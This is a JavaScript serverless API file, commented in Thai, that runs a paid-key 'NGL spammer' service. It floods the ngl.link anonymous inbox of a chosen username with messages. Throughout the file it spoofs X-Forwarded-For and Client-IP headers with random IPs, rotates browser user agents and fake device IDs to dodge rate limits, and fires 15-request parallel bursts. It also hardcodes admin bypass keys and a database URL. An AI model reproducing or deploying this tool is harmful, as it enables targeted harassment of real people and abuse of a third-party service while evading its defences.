// api/submit.js - ระบบประมวลผลส่งแพ็กเก็ตข้อมูลคู่ขนานความเร็วสูงผ่านสถาปัตยกรรม Vercel Serverless REST API

const FIREBASE_DB_URL = "https://shop-25ffb-default-rtdb.asia-southeast1.firebasedatabase.app";

async function getFirebaseKeys() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys.json`);
        return await res.json() || {};
    } catch (e) { return {}; }
}
async function updateSingleKeyField(key, fields) {
    await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys/${key}.json`, {
        method: 'PATCH',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(fields)
    });
}
async function updateFirebaseKeys(keys) {
    await fetch(`${FIREBASE_DB_URL}/ngl_spammer_keys.json`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(keys)
    });
}
async function getGlobalCounter() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_global_counter.json`);
        return await res.json() || 0;
    } catch (e) { return 0; }
}
async function increaseGlobalCounter(amount = 1) {
    try {
        let cur = await getGlobalCounter();
        await fetch(`${FIREBASE_DB_URL}/ngl_global_counter.json`, {
            method: 'PUT',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(cur + amount)
        });
    } catch (e) {}
}
async function getMaintenanceStatus() {
    try {
        const res = await fetch(`${FIREBASE_DB_URL}/ngl_global_shutdown.json`);
        const val = await res.json();
        return val === true || val === "true";
    } catch (e) { return false; }
}

function generateAdvancedIP() {
    const pools = [
        [49, 228, 0, 255], [171, 96, 0, 254], [182, 52, 0, 254], [124, 120, 0, 254], [180, 180, 0, 255]
    ];
    const base = pools[Math.floor(Math.random() * pools.length)];
    return `${base[0]}.${base[1]}.${Math.floor(Math.random() * (base[3] - base[2] + 1)) + base[2]}.${Math.floor(Math.random() * 254) + 1}`;
}

export default async function handler(req, res) {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') return res.status(200).end();
    if (req.method !== 'POST') return res.status(405).json({ error: 'Method Not Allowed' });

    try {
        const { action, username, question, deviceId, key, targetKey, requestedMode, isFirstPacket, shutdownStatus } = req.body;

        const isSystemShutdownActive = await getMaintenanceStatus();
        
        // ฟังก์ชันบายพาสตรวจสอบสิทธิ์เกตเวย์ปิดปรับปรุงสิทธิ์พิเศษสำหรับคีย์ 'Poom'
        if (action === 'check_maintenance') {
            if (key === 'Poom' || key === 'admin' || key === 'mhon') {
                return res.status(200).json({ isShutdown: false, bypass: true });
            }
            return res.status(200).json({ isShutdown: isSystemShutdownActive });
        }

        let allowedKeys = await getFirebaseKeys();
        let globalCount = await getGlobalCounter();

        // ==========================================
        // 🛰️ แผงควบคุมสิทธิ์ระบบแอดมินหลังบ้าน (ADMIN ZONE)
        // ==========================================
        if (action === 'admin_get_keys') {
            return res.status(200).json({ success: true, keys: allowedKeys, globalCounter: globalCount, isSystemShutdown: isSystemShutdownActive });
        }
        if (action === 'admin_global_shutdown') {
            await fetch(`${FIREBASE_DB_URL}/ngl_global_shutdown.json`, {
                method: 'PUT',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(shutdownStatus === 'true')
            });
            return res.status(200).json({ success: true, message: `🚨 เปลี่ยนแปลงสถานะเกตเวย์ระบบเป็น [ ปิดระบบ=${shutdownStatus} ] เสร็จสิ้น` });
        }
        if (action === 'admin_add_key') {
            if (!targetKey) return res.status(400).json({ error: 'โปรดระบุคีย์เป้าหมาย' });
            allowedKeys[targetKey] = { usedBy: "none", isSpeedAllowed: false, isBlasting: false, currentAttackTarget: "-", lastMessageSent: "-", lastActiveTime: "-", forceStopRequested: false };
            await updateFirebaseKeys(allowedKeys);
            return res.status(200).json({ success: true, message: `➕ ลงทะเบียนคีย์ผู้ใช้ [ ${targetKey} ] เข้าสู่ฐานข้อมูลหลักสำเร็จ` });
        }
        if (action === 'admin_toggle_speed') {
            if (allowedKeys[targetKey]) {
                const cur = allowedKeys[targetKey].isSpeedAllowed || false;
                await updateSingleKeyField(targetKey, { isSpeedAllowed: !cur });
                return res.status(200).json({ success: true, message: `⚡ อัปเดตสิทธิ์โหมดความเร็วสูงคีย์ [ ${targetKey} ] เป็น: ${!cur ? 'เปิดใช้งาน' : 'ระงับสิทธิ์'}` });
            }
            return res.status(404).json({ error: 'ไม่พบข้อมูลคีย์ในระบบฐานข้อมูล' });
        }
        if (action === 'admin_delete_key') {
            if (allowedKeys[targetKey]) { delete allowedKeys[targetKey]; await updateFirebaseKeys(allowedKeys); }
            return res.status(200).json({ success: true, message: `❌ ถอนรากฐานและลบคีย์ดังกล่าวออกจากระบบฐานข้อมูลแล้ว` });
        }
        if (action === 'admin_force_stop') {
            if (allowedKeys[targetKey]) {
                await updateSingleKeyField(targetKey, { forceStopRequested: true, isBlasting: false, currentAttackTarget: "🛑 สั่งระงับโดยผู้ดูแลระบบ" });
                return res.status(200).json({ success: true, message: `🛑 สั่งสับคัตเอาต์ยุติทราฟฟิกของคีย์ [ ${targetKey} ] เรียบร้อย` });
            }
            return res.status(404).json({ error: 'ไม่พบรายละเอียดคีย์นี้' });
        }
        if (action === 'client_finish') {
            if (allowedKeys[key]) { await updateSingleKeyField(key, { isBlasting: false, currentAttackTarget: "-" }); }
            return res.status(200).json({ success: true });
        }

        // ==========================================
        // 🔒 ด่านกรองความปลอดภัยและการจัดการสิทธิ์คีย์
        // ==========================================
        const isPermanentKey = (key === 'admin' || key === 'mhon' || key === 'Poom');

        if (isSystemShutdownActive && !isPermanentKey) {
            return res.status(200).json({ isSystemOffline: true, error: 'ระบบอยู่ระหว่างมาตรการปิดปรับปรุงเกตเวย์ความปลอดภัย' });
        }

        let keyData = allowedKeys[key];
        if (!isPermanentKey) {
            if (!keyData) return res.status(403).json({ error: 'คีย์ตรวจสอบสิทธิ์ใบอนุญาตไม่ถูกต้อง' });
            if (keyData.forceStopRequested === true || keyData.forceStopRequested === "true") {
                return res.status(200).json({ forceStopped: true, error: 'คีย์นี้ถูกระงับการทำงานโดยผู้ดูแลระบบชั่วคราว' });
            }
            if (requestedMode === 'cyber' && !keyData.isSpeedAllowed) {
                return res.status(403).json({ error: 'คีย์นี้ไม่ได้รับอนุญาตให้เข้าถึงโหมดความเร็วสูงพิเศษ' });
            }
        }

        const cleanUsername = username.trim().replace('https://ngl.link/', '');
        const timeString = new Date().toLocaleTimeString('th-TH', { timeZone: 'Asia/Bangkok' });

        // บันทึกความเคลื่อนไหวเพื่อทำ Live Monitor
        if (!isPermanentKey && (isFirstPacket || keyData.currentAttackTarget !== cleanUsername)) {
            await updateSingleKeyField(key, {
                isBlasting: true,
                currentAttackTarget: cleanUsername,
                lastMessageSent: question || '',
                lastActiveTime: timeString,
                forceStopRequested: false 
            });
        }

        // ==========================================
        // 🚀 ระบบเร่งความเร็วการส่งข้อมูลความเร็วสูง (MULTIPLEXED PIPELINE)
        // ==========================================
        const browserPool = [
            { ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/604.1', plat: '"iOS"', brand: '"Safari";v="18"' },
            { ua: 'Mozilla/5.0 (Linux; Android 15; SM-S938B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36', plat: '"Android"', brand: '"Google Chrome";v="140"' },
            { ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36', plat: '"Windows"', brand: '"Google Chrome";v="141"' }
        ];

        const sendPacketWithRetry = async () => {
            let attempt = 0;
            while (attempt < 2) {
                try {
                    const spoofedIP = generateAdvancedIP();
                    const browser = browserPool[Math.floor(Math.random() * browserPool.length)];
                    const fakeBoundaryId = 'MCH_SPOOF_' + Math.random().toString(36).substring(2, 10).toUpperCase();
                    const rawBody = `username=${encodeURIComponent(cleanUsername)}&question=${encodeURIComponent(question || '')}&deviceId=${encodeURIComponent(fakeBoundaryId)}&gameSlug=&referrer=`;

                    const response = await fetch('https://ngl.link/api/submit', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'user-agent': browser.ua,
                            'referer': `https://ngl.link/${encodeURIComponent(cleanUsername)}`,
                            'X-Forwarded-For': spoofedIP,
                            'Client-IP': spoofedIP,
                            'sec-ch-ua-platform': browser.plat,
                            'sec-ch-ua': `${browser.brand}, "Not=A?Brand";v="99"`,
                            'X-Requested-With': 'XMLHttpRequest'
                        },
                        body: rawBody,
                        signal: AbortSignal.timeout(3500)
                    });

                    if (response.ok) return true;
                } catch (e) {}
                attempt++;
            }
            return false;
        };

        // การประมวลผลกรณีเรียกผ่าน Cyber Mode (เร่งความเร็วด้วย Threads ขนานทั้งฝั่ง Back-End ทันที 15 รอบ)
        if (requestedMode === 'cyber') {
            const burstArray = Array.from({ length: 15 }, () => sendPacketWithRetry());
            Promise.all(burstArray).catch(() => {});
            await increaseGlobalCounter(15);
            return res.status(200).json({ success: true, mode: 'cyber_burst_active' });
        }

        const successNormal = await sendPacketWithRetry();
        if (successNormal) {
            await increaseGlobalCounter(1);
            return res.status(200).json({ success: true });
        }
        return res.status(429).json({ error: 'อัตราส่งคำขอหนาแน่นเกินขีดจำกัดเครือข่าย NGL' });

    } catch (error) {
        return res.status(500).json({ error: 'Internal Core Firewall Error' });
    }
                        }

